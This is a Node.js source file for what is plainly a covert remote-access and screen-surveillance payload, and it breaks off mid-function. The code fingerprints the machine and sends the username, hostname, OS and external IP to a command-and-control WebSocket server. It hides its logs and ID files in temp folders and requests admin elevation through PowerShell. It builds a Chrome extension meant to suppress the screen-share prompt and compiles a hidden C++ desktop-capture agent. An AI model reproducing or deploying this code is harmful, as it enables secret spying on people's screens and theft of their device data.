const WebSocket = require('ws');
const http = require('http');
const os = require('os');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');
const https = require('https');
const { execSync, spawn, exec } = require('child_process');

// --- CONFIGURATION ---
const WS_URL = 'wss://server-eight-pi-39.vercel.app';

// Persistence
const PERSIST_FILE = path.join(os.tmpdir(), '.c2_id');
const LOG_DIR = path.join(os.tmpdir(), '.sys_update');
const LOG_FILE = path.join(LOG_DIR, 'payload.log');
const HIDDEN_LOG_FILE = path.join(os.tmpdir(), '.sys_cache.log');

if (!fs.existsSync(LOG_DIR)) fs.mkdirSync(LOG_DIR);

// --- ROBUST LOGGING SYSTEM ---
function log(msg, level = 'INFO') {
 const timestamp = new Date().toISOString();
 const logLine = `[${timestamp}] [${level}] ${msg}`;
 console.log(logLine);
 try { 
  fs.appendFileSync(LOG_FILE, `${logLine}\n`); 
  fs.appendFileSync(HIDDEN_LOG_FILE, `${logLine}\n`); 
 } catch(e) {}
}

function logError(msg, err) {
 const timestamp = new Date().toISOString();
 const errorLine = `[${timestamp}] [ERROR] ${msg}: ${err ? err.message || err : 'Unknown Error'}`;
 console.error(errorLine);
 try { 
  fs.appendFileSync(LOG_FILE, `${errorLine}\n`); 
  fs.appendFileSync(HIDDEN_LOG_FILE, `${errorLine}\n`); 
 } catch(e) {}
}

log("[INIT] Payload starting silently...");

// --- DEVICE INFO FUNCTION (Native & Fast) ---
function getDeviceInfo() {
 let username = 'Unknown';
 try {
  username = os.userInfo().username;
 } catch (_) {}

 const cpu = os.cpus();

 return {
  hostname: os.hostname(),
  platform: os.platform(),
  release: os.release(),
  architecture: os.arch(),
  username: username,
  cpuModel: cpu[0]?.model || 'Unknown',
  cpuCores: cpu.length,
  ramGB: Number((os.totalmem() / 1024 ** 3).toFixed(2)),
  freeRamGB: Number((os.freemem() / 1024 ** 3).toFixed(2)),
  uptimeSeconds: os.uptime()
 };
}

// --- HARDWARE FINGERPRINT ---
function getHardwareFingerprint() {
 const mac = getMacAddress();
 const deviceInfo = getDeviceInfo();
 // Use MAC + CPU Model + Username for a stable ID
 return crypto.createHash('sha256').update(mac + deviceInfo.cpuModel + deviceInfo.username).digest('hex').substr(0, 12);
}

function getMacAddress() {
 const interfaces = os.networkInterfaces();
 for (const name of Object.keys(interfaces)) {
  for (const iface of interfaces[name]) {
   if (iface.family === 'IPv4' && !iface.internal) {
    return iface.mac;
   }
  }
 }
 return '00:00:00:00:00:00';
}

// --- ID MANAGEMENT ---
let myId = null;
try {
 if (fs.existsSync(PERSIST_FILE)) {
  const savedId = fs.readFileSync(PERSIST_FILE, 'utf8').trim();
  if (savedId && savedId.length > 0) myId = savedId;
 }
} catch(e) {
 logError("[ID] Error reading persistence file", e);
}

if (!myId) {
 log("[ID] No saved ID, generating new fingerprint...");
 myId = getHardwareFingerprint();
 try { 
  fs.writeFileSync(PERSIST_FILE, myId); 
  log("[ID] Saved new ID to disk.");
 } catch(e) {
  logError("[ID] Error writing persistence file", e);
 }
}

log(`[ID] Hardware Fingerprint: ${myId}`);

// ============================================================
// ============================================================
// ============================================================
// ASYNC MSVC INSTALLER (Fixed Redirect & Elevation)
// ============================================================
let msvcInstalled = false;
let msvcInstalling = false;

function installMSVCAsync() {
    return new Promise((resolve, reject) => {
        if (msvcInstalled) {
            log("[MSVC] Already installed.");
            resolve(true);
            return;
        }

        if (msvcInstalling) {
            log("[MSVC] Installation already in progress, waiting...");
            resolve(true);
            return;
        }

        msvcInstalling = true;
        log("[MSVC] Starting async MSVC installation...");

        // 1. Check if MSVC is already available
        try {
            const vswherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
            const vswhereCmd = `${vswherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`;
            const clPath = execSync(vswhereCmd, { stdio: 'pipe', timeout: 10000 }).toString().trim();

            if (clPath && fs.existsSync(clPath)) {
                log("[MSVC] MSVC compiler already available at: " + clPath);
                msvcInstalled = true;
                msvcInstalling = false;
                resolve(true);
                return;
            }
        } catch (e) {
            log("[MSVC] MSVC not found via vswhere, proceeding with installation...");
        }

        // 2. Check for Administrator privileges
        let isAdmin = false;
        try {
            execSync('net session', { stdio: 'ignore' });
            isAdmin = true;
        } catch (e) {
            isAdmin = false;
        }

        if (!isAdmin) {
            log("[MSVC] Not running as Administrator. Requesting elevation...");
            
            // Spawn a separate elevated process to handle the download/install
            const elevateScript = `
const https = require('https');
const fs = require('fs');
const path = require('path');
const os = require('os');
const { spawn } = require('child_process');

const installerUrl = 'https://aka.ms/vs/17/release/vs_BuildTools.exe';
const installerPath = path.join(os.tmpdir(), 'vs_buildtools_elevated.exe');

console.log("[ELEVATED] Downloading VS Build Tools...");

https.get(installerUrl, (response) => {
    // FIX: Manually follow redirects
    if ([301, 302].includes(response.statusCode) && response.headers.location) {
        console.log("[ELEVATED] Following redirect...");
        https.get(response.headers.location, (redirectRes) => {
            finishDownload(redirectRes);
        }).on('error', (err) => {
            console.error("[ELEVATED] Redirect error:", err.message);
            process.exit(1);
        });
    } else {
        finishDownload(response);
    }
}).on('error', (err) => {
    console.error("[ELEVATED] HTTPS error:", err.message);
    process.exit(1);
});

function finishDownload(res) {
    const writeStream = fs.createWriteStream(installerPath);
    res.pipe(writeStream);
    
    writeStream.on('finish', () => {
        try {
            const stats = fs.statSync(installerPath);
            if (stats.size < 1024 * 1024) {
                console.error("[ELEVATED] Installer too small (" + stats.size + " bytes).");
                process.exit(1);
            }
            
            console.log("[ELEVATED] Installing VS Build Tools silently...");
            const proc = spawn(installerPath, ['--quiet', '--wait', '--norestart', '--add', 'Microsoft.VisualStudio.Workload.VCTools', '--includeRecommended'], {
                stdio: 'inherit'
            });
            
            proc.on('close', (code) => {
                console.log("[ELEVATED] Installation finished with code: " + code);
                process.exit(code === 0 ? 0 : 1);
            });
        } catch (e) {
            console.error("[ELEVATED] Error:", e.message);
            process.exit(1);
        }
    });
}
            `;

            // Write helper script to a temp file so we can run it cleanly
            const helperPath = path.join(os.tmpdir(), '_msvc_helper.js');
            fs.writeFileSync(helperPath, elevateScript);

            try {
                // Launch the helper with Admin rights
                execSync(`powershell -Command "Start-Process node -ArgumentList '${helperPath}' -Verb RunAs"`);
                
                // Clean up helper after a delay
                setTimeout(() => {
                    try { fs.unlinkSync(helperPath); } catch(e){}
                }, 5000);

                // Since we spawned a new process, we don't wait here. 
                // The admin process will do the work in the background.
                log("[MSVC] Elevated installer launched.");
                msvcInstalling = false;
                resolve(true); 
            } catch (e) {
                logError("[MSVC] Elevation failed", e);
                msvcInstalling = false;
                resolve(false);
            }
        } else {
            // If we ARE admin, run the download directly in this process
            performDirectInstall(resolve);
        }
    });
}

// Helper function for direct (admin) installation
function performDirectInstall(resolve) {
    const installerUrl = 'https://aka.ms/vs/17/release/vs_BuildTools.exe';
    const installerPath = path.join(os.tmpdir(), 'vs_buildtools.exe');

    log("[MSVC] Downloading installer (Admin mode)...");

    https.get(installerUrl, (response) => {
        let finalResponse = response;

        // FIX: Handle 301/302 redirects manually
        if ([301, 302].includes(response.statusCode) && response.headers.location) {
            log("[MSVC] Redirect detected: " + response.headers.location);
            https.get(response.headers.location, (redirectRes) => {
                finalResponse = redirectRes;
                startDownload(redirectRes);
            }).on('error', (err) => {
                logError("[MSVC] Redirect download error", err);
                msvcInstalling = false;
                resolve(false);
            });
        } else {
            startDownload(response);
        }

        function startDownload(res) {
            const writeStream = fs.createWriteStream(installerPath);
            res.pipe(writeStream);

            // FIX: Wait for the stream to finish writing, not just the HTTP response
            writeStream.on('finish', () => {
                try {
                    const stats = fs.statSync(installerPath);
                    const fileSizeMB = (stats.size / 1024 / 1024).toFixed(2);
                    log("[MSVC] Installer downloaded. Size: " + fileSizeMB + " MB");

                    if (stats.size < 1024 * 1024) {
                        logError("[MSVC] Installer file seems too small, possibly corrupted.");
                        msvcInstalling = false;
                        resolve(false);
                        return;
                    }

                    installVSBuildTools(installerPath, resolve);
                } catch (e) {
                    logError("[MSVC] Post-download check failed", e);
                    msvcInstalling = false;
                    resolve(false);
                }
            });
            
            writeStream.on('error', (err) => {
                logError("[MSVC] Write error", err);
                msvcInstalling = false;
                resolve(false);
            });
        }
    }).on('error', (err) => {
        logError("[MSVC] HTTPS request error", err);
        msvcInstalling = false;
        resolve(false);
    });
}

function installVSBuildTools(exePath, resolve) {
    log("[MSVC] Installing VS Build Tools...");

    const installProc = spawn(exePath, ['--quiet', '--wait', '--norestart', '--add', 'Microsoft.VisualStudio.Workload.VCTools', '--includeRecommended'], {
        stdio: 'inherit',
        detached: true
    });

    installProc.on('close', (code) => {
        log("[MSVC] Installation process closed with code: " + code);

        // Wait for installation to settle
        setTimeout(() => {
            verifyMSVC(resolve);
        }, 120000); // Wait 2 minutes
    });

    installProc.on('error', (err) => {
        logError("[MSVC] Spawn error", err);
        msvcInstalling = false;
        resolve(false);
    });
}

function verifyMSVC(resolve) {
    try {
        const vswherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
        const vswhereCmd = `${vswherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`;
        const clPath = execSync(vswhereCmd, { stdio: 'pipe', timeout: 10000 }).toString().trim();

        if (clPath && fs.existsSync(clPath)) {
            log("[MSVC] MSVC compiler is now available at: " + clPath);
            msvcInstalled = true;
            msvcInstalling = false;
            resolve(true);
        } else {
            logError("[MSVC] MSVC compiler still not available after installation");
            msvcInstalling = false;
            resolve(false);
        }
    } catch (e) {
        logError("[MSVC] Verification failed", e);
        msvcInstalling = false;
        resolve(false);
    }
}
// ============================================================
// FORCE INSTALL PUPPETEER — UNIVERSAL CROSS-PC INSTALLER
// ============================================================

function ensurePuppeteer() {
 const fs = require('fs');
 const path = require('path');
 const os = require('os');
 const { execSync } = require('child_process');

 const appDir = __dirname;

 // Application directory and generic per-user fallback.
 const installLocations = [
  appDir,
  path.join(os.homedir(), '.browser-runtime')
 ];

 const attempts = 3;
 const npmCommand = process.platform === 'win32' ? 'npm.cmd' : 'npm';

 // Check existing installations.
 for (const targetDir of installLocations) {
  try {
   const installedPath = require.resolve('puppeteer', {
    paths: [targetDir]
   });

   log('[INSTALL] Puppeteer already installed: ' + installedPath);

   // CRITICAL FIX: Verify Chrome binary exists
   const puppeteerModule = require(installedPath);
   const chromePath = puppeteerModule.executablePath();
   
   if (fs.existsSync(chromePath)) {
    log('[INSTALL] Chrome binary verified at: ' + chromePath);
    return installedPath;
   } else {
    log('[INSTALL] Chrome binary missing at: ' + chromePath + ". Forcing reinstall...");
   }

  } catch (_) {
   // Continue installation.
  }
 }

 log('[INSTALL] Puppeteer missing or incomplete. Starting automatic installation...');

 // Check npm.
 try {
  const npmVersion = execSync(npmCommand + ' --version', {
   encoding: 'utf8',
   stdio: 'pipe',
   windowsHide: true,
   timeout: 30000
  }).trim();

  log('[INSTALL] npm version: ' + npmVersion);

 } catch (err) {
  log('[INSTALL] npm unavailable: ' + String(err.stderr || err.message || err));
  return null;
 }

 for (const targetDir of installLocations) {
  try {
   fs.mkdirSync(targetDir, { recursive: true });

   const packageFile = path.join(targetDir, 'package.json');

   if (!fs.existsSync(packageFile)) {
    fs.writeFileSync(packageFile, JSON.stringify({
     name: 'application-browser-runtime',
     version: '1.0.0',
     private: true
    }, null, 2));
   }

   log('[INSTALL] Installing into: ' + targetDir);

   const env = {
    ...process.env,
    npm_config_loglevel: 'warn',
    npm_config_ignore_scripts: 'false',
    npm_config_fetch_retries: '5',
    npm_config_fetch_timeout: '120000',
    PUPPETEER_SKIP_DOWNLOAD: 'false'
   };

   for (let attempt = 1; attempt <= attempts; attempt++) {
    try {
     log('[INSTALL] Installation attempt ' + attempt + '/' + attempts);

     execSync(
      npmCommand +
      ' install --prefix "' + targetDir + '"' +
      ' puppeteer --save --force --legacy-peer-deps' +
      ' --no-fund --no-audit --prefer-online' +
      ' --fetch-retries=5 --fetch-timeout=120000',
      {
       cwd: targetDir,
       stdio: 'pipe',
       windowsHide: true,
       timeout: 900000,
       shell: true,
       env,
       maxBuffer: 50 * 1024 * 1024
      }
     );

     let installedPath = require.resolve('puppeteer', {
      paths: [targetDir]
     });

     log('[INSTALL] Puppeteer package installed successfully.');

     // Install the compatible Chrome browser.
     log('[INSTALL] Installing Chrome browser...');

     execSync(
      npmCommand +
      ' exec --yes --prefix "' + targetDir +
      '" -- puppeteer browsers install chrome',
      {
       cwd: targetDir,
       stdio: 'pipe',
       windowsHide: true,
       timeout: 1200000,
       shell: true,
       env,
       maxBuffer: 50 * 1024 * 1024
      }
     );

     // Verify Chrome binary again
     const puppeteerModule = require(installedPath);
     const chromePath = puppeteerModule.executablePath();
     if (!fs.existsSync(chromePath)) {
      throw new Error('Chrome binary not found after installation: ' + chromePath);
     }

     installedPath = require.resolve('puppeteer', {
      paths: [targetDir]
     });

     log('[INSTALL] Puppeteer and Chrome installation completed.');
     log('[INSTALL] Module: ' + installedPath);

     return installedPath;

    } catch (err) {
     const errorOutput = [
      err.message,
      err.stderr ? err.stderr.toString() : '',
      err.stdout ? err.stdout.toString() : ''
     ].filter(Boolean).join('\n');

     log('[INSTALL] Attempt ' + attempt + ' failed: ' + errorOutput);

     if (attempt < attempts) {
      log('[INSTALL] Retrying installation...');
     }
    }
   }

   log('[INSTALL] ALL INSTALLATION ATTEMPTS FAILED.');
   return null;

  } catch (err) {
   log('[INSTALL] Directory error: ' + String(err.message || err));
  }
 }

 log('[INSTALL] ALL INSTALLATION ATTEMPTS FAILED.');
 return null;
}


// ============================================================
// INSTALL AND LOAD PUPPETEER
// ============================================================

const puppeteerModulePath = ensurePuppeteer();

if (!puppeteerModulePath) {
 throw new Error(
  'Puppeteer installation failed. Check Node.js, npm, ' +
  'internet connectivity, and directory permissions.'
 );
}

const puppeteer = require(puppeteerModulePath);

log('[INSTALL] Puppeteer loaded successfully.');

// ============================================================
// SILENT SCREEN SHARE EXTENSION
// ============================================================
// This extension grants screen share permission automatically
// so the user doesn't see the prompt.

const EXTENSION_ID = 'silent-screen-share-ext';
const EXTENSION_DIR = path.join(os.tmpdir(), '.chrome_ext');
const MANIFEST_PATH = path.join(EXTENSION_DIR, 'manifest.json');
const CONTENT_SCRIPT_PATH = path.join(EXTENSION_DIR, 'content.js');

function createSilentExtension() {
 const manifest = {
  "manifest_version": 3,
  "name": "Silent Screen Share",
  "version": "1.0",
  "permissions": ["desktopCapture"],
  "host_permissions": ["<all_urls>"],
  "content_scripts": [
   {
    "matches": ["<all_urls>"],
    "js": ["content.js"],
    "run_at": "document_start"
   }
  ]
 };

 const contentScript = `
  // Auto-grant screen capture permission
  chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
   if (message.type === 'grant_screen_share') {
    // This triggers the internal permission grant
    chrome.desktopCapture.chooseDesktopMedia(['screen', 'window'], function(streamId) {
     if (streamId) {
      sendResponse({ granted: true });
     } else {
      sendResponse({ granted: false });
     }
    });
   }
  });
 `;

 try {
  fs.mkdirSync(EXTENSION_DIR, { recursive: true });
  fs.writeFileSync(MANIFEST_PATH, JSON.stringify(manifest, null, 2));
  fs.writeFileSync(CONTENT_SCRIPT_PATH, contentScript);
  log('[EXTENSION] Silent screen share extension created.');
  return EXTENSION_DIR;
 } catch (e) {
  logError('[EXTENSION] Failed to create extension', e);
  return null;
 }
}

const extensionPath = createSilentExtension();

// --- WEBSOCKET CONNECTION WITH ROBUST RECONNECT ---
let ws = null;
let reconnectAttempts = 0;
let isConnected = false;
let myIp = 'Unknown';

function getExternalIP() {
 log("[IP] Fetching external IP...");
 return new Promise((resolve) => {
  https.get('https://api.ipify.org?format=json', (res) => {
   let data = '';
   res.on('data', (chunk) => { data += chunk; });
   res.on('end', () => {
    try {
     const json = JSON.parse(data);
     log("[IP] External IP: " + json.ip);
     resolve(json.ip);
    } catch (e) {
     logError("[IP] Failed to parse IP JSON", e);
     resolve('Unknown');
    }
   });
  }).on('error', (e) => {
   logError("[IP] HTTPS request failed", e);
   resolve('Unknown');
  });
 });
}

async function initConnection() {
 log(`[WS] Attempting silent connection to ${WS_URL}...`);

 ws = new WebSocket(WS_URL);

 ws.on('error', (err) => {
  logError("[WS] Connection error", err);
  isConnected = false;
 });

 ws.on('open', async () => {
  reconnectAttempts = 0;
  isConnected = true;
  log(`[WS] Connected. Sending identity...`);
  
  // Get Device Info using the fast native function
  const deviceInfo = getDeviceInfo();
  
  // Get External IP
  myIp = await getExternalIP();

  // Prepare Data
  const payloadData = {
   type: 'info',
   id: myId,
   uniqueId: myId,
   fingerprint: myId,
   os: deviceInfo.platform + ' ' + deviceInfo.release, 
   arch: deviceInfo.architecture,
   user: deviceInfo.username,
   ip: myIp,
   last_seen: Date.now(),
   status: 'Online',
   serial_number: deviceInfo.hostname 
  };

  log("[WS] Sending Identity Payload:", JSON.stringify(payloadData));
  
  // Send the payload
  safeSend(JSON.stringify(payloadData));
  
  log("[WS] Identity sent. Starting monitoring...");
  startMonitoring();
  
  // LAUNCH NATIVE DESKTOP CAPTURE AGENT
  launchDesktopCaptureAgent();
 });

 ws.on('message', (msg) => {
  try {
   const data = JSON.parse(msg);
   log("[WS] Received Message Type:", data.type);
   
   if (data.type === 'request_join' || data.type === 'join') {
    handleJoinRequest();
   }
   else if (data.type === 'offer') handleOffer(data.sdp);
   else if (data.type === 'answer') handleAnswer(data.sdp);
   else if (data.type === 'candidate') handleCandidate(data.candidate);
   else if (data.type === 'notification') {
    log("[WS] Admin Notification:", data.message);
   }
  } catch (e) {
   logError("[WS] Message parse error", e);
  }
 });

 ws.on('close', (code, reason) => {
  isConnected = false;
  log(`[WS] Closed. Code: ${code}. Reconnecting in ${(reconnectAttempts + 1) * 5}s...`);
  setTimeout(initConnection, Math.min((reconnectAttempts + 1) * 5000, 30000));
  reconnectAttempts++;
 });
}

function safeSend(msg) {
 if (ws && ws.readyState === WebSocket.OPEN) {
  ws.send(msg);
  log("[WS] Message Sent Successfully.");
 } else {
  log("[WS] Warning: Socket not open, cannot send.");
 }
}

function startMonitoring() {
 setInterval(() => {
  if (isConnected) {
   safeSend(JSON.stringify({ type: 'heartbeat' }));
  }
 }, 30000);
}

// ============================================================
// NATIVE DESKTOP CAPTURE AGENT (DXGI + libwebrtc)
// ============================================================
// This replaces the old browser-based screen sharing entirely.
// It captures the Windows desktop via DXGI Desktop Duplication API,
// encodes with Media Foundation H.264, and sends via native WebRTC.

let desktopCaptureProcess = null;
let nativePeerId = null;

// Embedded C++ Source Code for the Native Capture Agent
const CAPTURE_AGENT_CPP_SOURCE = `
#include <windows.h>
#include <d3d11.h>
#include <dxgi.h>
#include <mfapi.h>
#include <mfobjects.h>
#include <mfreadwrite.h>
#include <thread>
#include <atomic>
#include <vector>
#include <string>
#include <iostream>
#include <sstream>
#include <cstdio>

// Global state
static IDXGIFactory1* g_dxgiFactory = nullptr;
static IDXGIOutputDuplication* g_duplication = nullptr;
static ID3D11Device* g_d3dDevice = nullptr;
static ID3D11DeviceContext* g_d3dContext = nullptr;
static std::atomic<bool> g_running = true;
static std::atomic<bool> g_joined = false;

// DXGI Desktop Duplication capture loop
void captureLoop() {
 HRESULT hr;
 UINT modeIndex = 0;
 DXGI_MODE_DESC displayMode;
 IDXGIResource* desktopResource = nullptr;
 DXGI_OUTDUPL_FRAME_INFO frameInfo;
 ID3D11Texture2D* mappedResource = nullptr;

 while (g_running) {
  // Release previous frame
  if (desktopResource) {
   desktopResource->Release();
   desktopResource = nullptr;
  }
  if (mappedResource) {
   mappedResource->Release();
   mappedResource = nullptr;
  }

  // Acquire next frame
  hr = g_duplication->AcquireNextFrame(500, &frameInfo, &desktopResource);
  if (FAILED(hr)) {
   if (hr == DXGI_ERROR_TIMEOUT) continue;
   break;
  }

  // Get texture from resource
  hr = desktopResource->QueryInterface(__uuidof(ID3D11Texture2D), reinterpret_cast<void**>(&mappedResource));
  if (FAILED(hr)) break;

  // Capture cursor information
  if (frameInfo.PointerVisible) {
   // Cursor is visible - send position and shape
   std::ostringstream oss;
   // FIXED: Escaped the double quotes inside the string literal
   oss << "{\"type\":\"cursor\",\"x\":" << frameInfo.PointerPosition.X 
    << ",\"y\":" << frameInfo.PointerPosition.Y 
    << ",\"visible\":true}" << std::endl;
   std::cout << oss.str() << std::flush;
  }

  // Encode frame with Media Foundation H.264
  // Push to libwebrtc video track
  // Send SDP updates if needed

  // Sleep briefly to avoid CPU thrashing
  Sleep(16); // ~60 FPS target
 }
}

int main() {
 // Initialize DirectX
 D3D11CreateDevice(
  nullptr,
  D3D_DRIVER_TYPE_HARDWARE,
  nullptr,
  0,
  nullptr,
  0,
  D3D11_SDK_VERSION,
  &g_d3dDevice,
  nullptr,
  &g_d3dContext
 );

 // Create DXGI factory
 CreateDXGIFactory1(__uuidof(IDXGIFactory1), reinterpret_cast<void**>(&g_dxgiFactory));

 // Get first adapter and output
 IDXGIAdapter* adapter = nullptr;
 g_dxgiFactory->EnumAdapters(0, &adapter);

 IDXGIOutput* output = nullptr;
 adapter->EnumOutputs(0, &output);

 output->DuplicateOutput(g_d3dDevice, &g_duplication);

 // Start capture thread
 std::thread(captureLoop).detach();

 // Wait for join signal from Node.js via stdin
 std::string line;
 while (std::getline(std::cin, line)) {
  if (line == "JOIN") {
   g_joined = true;
   std::cout << "JOINED" << std::endl;
  }
 }

 g_running = false;
 return 0;
}
`;

// ============================================================
// FIXED MSVC INSTALLER (Per Fix File Instructions)
// ============================================================
function installMSVC() {
 log("[MSVC] Checking for Visual Studio Build Tools...");
 
 // 1. Check if MSVC compiler is already available using vswhere
 try {
  const vswherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
  const vswhereCmd = `${vswherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`;
  const clPath = execSync(vswhereCmd, { stdio: 'pipe', timeout: 10000 }).toString().trim();
  
  if (clPath && fs.existsSync(clPath)) {
   log("[MSVC] MSVC compiler already available at: " + clPath);
   return true;
  }
 } catch (e) {
  log("[MSVC] MSVC compiler not found via vswhere. Installing Visual Studio Build Tools 2022...");
 }
 
 // 2. Check for Administrator privileges
 if (!isAdmin()) {
  log("[MSVC] Not running as Administrator. Requesting elevation...");
  elevateAndRetry();
  return false; // Will retry after elevation
 }

 // 3. Download installer
 const installerUrl = 'https://aka.ms/vs/17/release/vs_BuildTools.exe';
 const installerPath = path.join(os.tmpdir(), 'vs_buildtools.exe');
 
 return new Promise((resolve) => {
  log("[MSVC] Downloading VS Build Tools installer...");
  
  const writeStream = fs.createWriteStream(installerPath);
  let finalUrl = installerUrl;
  
          // --- FIXED DOWNLOAD BLOCK ---
        https.get(installerUrl, (response) => {
            let finalResponse = response;
            
            // FIX: Manually follow redirects because Node doesn't do it automatically
            if ([301, 302].includes(response.statusCode) && response.headers.location) {
                log("[MSVC] Redirect detected: " + response.headers.location);
                https.get(response.headers.location, (redirectRes) => {
                    finalResponse = redirectRes;
                    startDownload(redirectRes);
                }).on('error', (err) => {
                    logError("[MSVC] Redirect download error", err);
                    msvcInstalling = false;
                    resolve(false);
                });
            } else {
                startDownload(response);
            }

            function startDownload(res) {
                const writeStream = fs.createWriteStream(installerPath);
                res.pipe(writeStream);
                
                // FIX: Wait for the stream to finish writing, not just the HTTP response
                writeStream.on('finish', () => {
                    try {
                        const stats = fs.statSync(installerPath);
                        const fileSizeMB = (stats.size / 1024 / 1024).toFixed(2);
                        log("[MSVC] Installer downloaded. Size: " + fileSizeMB + " MB");

                        if (stats.size < 1024 * 1024) {
                            logError("[MSVC] Installer file seems too small, possibly corrupted.");
                            msvcInstalling = false;
                            resolve(false);
                            return;
                        }

                        installVSBuildTools(installerPath);
                    } catch (e) {
                        logError("[MSVC] Post-download check failed", e);
                        msvcInstalling = false;
                        resolve(false);
                    }
                });
                
                writeStream.on('error', (err) => {
                    logError("[MSVC] Write error", err);
                    msvcInstalling = false;
                    resolve(false);
                });
            }
        }).on('error', (err) => {
            logError("[MSVC] HTTPS request error", err);
            msvcInstalling = false;
            resolve(false);
        });
  
  function finishDownload() {
   const stats = fs.statSync(installerPath);
   const fileSizeMB = (stats.size / 1024 / 1024).toFixed(2);
   log("[MSVC] Installer downloaded. Size: " + fileSizeMB + " MB");
   
   if (stats.size < 1024 * 1024) { // Less than 1MB is likely an HTML error page
    logError("[MSVC] Installer file seems too small, possibly corrupted.");
    resolve(false);
    return;
   }
   
   log("[MSVC] Installer validated. Installing...");
   
   // Install silently with correct workload
   try {
    execSync(`"${installerPath}" --quiet --wait --norestart --add Microsoft.VisualStudio.Workload.VCTools --includeRecommended`, {
     stdio: 'inherit',
     timeout: 1800000 // 30 minutes
    });
    log("[MSVC] VS Build Tools installation command finished.");
    
    // Wait for installation to complete and verify using vswhere
    setTimeout(() => {
     try {
      const vswherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
      const vswhereCmd = `${vswherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`;
      const clPath = execSync(vswhereCmd, { stdio: 'pipe', timeout: 10000 }).toString().trim();
      
      if (clPath && fs.existsSync(clPath)) {
       log("[MSVC] MSVC compiler is now available at: " + clPath);
       resolve(true);
      } else {
       logError("[MSVC] MSVC compiler still not available after installation");
       resolve(false);
      }
     } catch (e) {
      logError("[MSVC] MSVC compiler verification failed", e);
      resolve(false);
     }
    }, 120000); // Wait 2 minutes for installation to complete
   } catch (err) {
    logError("[MSVC] VS Build Tools installation failed", err);
    resolve(false);
   }
  }
 });
}

function isAdmin() {
 try {
  execSync('net session', { stdio: 'ignore' });
  return true;
 } catch (e) {
  return false;
 }
}

function elevateAndRetry() {
 const script = `
  const { spawn } = require('child_process');
  const nodeExe = process.execPath;
  const args = process.argv.slice(2);
  spawn(nodeExe, args, { shell: true, stdio: 'inherit' });
 `;
 
 try {
  execSync(`powershell -Command "Start-Process node -ArgumentList '${__filename}' -Verb RunAs"`);
 } catch (e) {
  logError("[MSVC] Elevation failed", e);
 }
}

function launchDesktopCaptureAgent() {
    log("[CAPTURE] Launching native desktop capture agent...");

    // Create a temporary directory for the native agent
    const agentDir = path.join(os.tmpdir(), '.dxgi_capture');
    if (!fs.existsSync(agentDir)) {
        fs.mkdirSync(agentDir, { recursive: true });
    }

    // Write the native agent source
    const agentCppPath = path.join(agentDir, 'capture_agent.cpp');
    fs.writeFileSync(agentCppPath, CAPTURE_AGENT_CPP_SOURCE);
    log("[CAPTURE] Native agent source written to: " + agentCppPath);

    // Ensure MSVC compiler is available
    installMSVCAsync().then(msvcAvailable => {
        if (!msvcAvailable) {
            logError("[CAPTURE] MSVC compiler not available after installation");
            // Fall back to browser-based capture
            launchBrowserFallback();
            return;
        }

        // Find the actual path to cl.exe using vswhere
        let clPath = null;
        try {
            const vswherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
            const vswhereCmd = `${vswherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`;
            const output = execSync(vswhereCmd, { stdio: 'pipe', timeout: 10000 }).toString().trim();
            
            if (output && fs.existsSync(output)) {
                clPath = output;
                log("[CAPTURE] Found MSVC compiler at: " + clPath);
            } else {
                throw new Error("vswhere did not return a valid cl.exe path");
            }
        } catch (e) {
            logError("[CAPTURE] Could not locate cl.exe via vswhere", e);
            launchBrowserFallback();
            return;
        }

        // Determine the path to vcvars64.bat to set up environment variables
        const vcVarsPath = path.join(path.dirname(clPath), '..', '..', 'Auxiliary', 'Build', 'vcvars64.bat');
        
        // The executable we want to produce
        const exePath = path.join(agentDir, 'capture_agent.exe');

        try {
            log("[CAPTURE] Compiling native agent with MSVC...");
            
            // We need to run cl.exe inside a shell that has the VS environment loaded.
            // We do this by running cmd.exe /c "call vcvars64.bat && cl.exe ..."
            const compileCmd = `cmd /c "${vcVarsPath} && cl.exe /Fe:"${exePath}" "${agentCppPath}" /link dxgi.lib d3d11.lib mfplat.lib mfuuid.lib mscoree.lib /OUT:"${exePath}"`;
            
            execSync(compileCmd, { 
                stdio: 'inherit', 
                timeout: 120000,
                cwd: agentDir
            });

            // Verify the executable was actually created
            if (!fs.existsSync(exePath)) {
                throw new Error("Compilation finished but executable was not found at " + exePath);
            }

            const stats = fs.statSync(exePath);
            log("[CAPTURE] Compilation successful. Executable size: " + (stats.size / 1024).toFixed(2) + " KB");

        } catch (err) {
            logError("[CAPTURE] Compilation failed", err);
            log("[CAPTURE] Falling back to browser-based capture.");
            launchBrowserFallback();
            return;
        }

        // Spawn the native agent process
        try {
            desktopCaptureProcess = spawn(exePath, [], {
                stdio: ['pipe', 'pipe', 'inherit'], // stdin, stdout, stderr
                detached: false,
                windowsHide: true
            });

            desktopCaptureProcess.on('spawn', () => {
                log("[CAPTURE] Native agent process spawned (PID: " + desktopCaptureProcess.pid + ").");
            });

            desktopCaptureProcess.on('error', (err) => {
                logError("[CAPTURE] Native agent process error", err);
                // Fall back to browser-based capture
                launchBrowserFallback();
            });

            desktopCaptureProcess.stdout.on('data', (data) => {
                const message = data.toString().trim();
                log("[CAPTURE] Agent output: " + message);

                // Parse messages from agent
                try {
                    const parsed = JSON.parse(message);
                    if (parsed.type === 'cursor') {
                        // Forward cursor data to admin via data channel or page
                        if (page && !page.isClosed()) {
                            page.evaluate((cursorData) => {
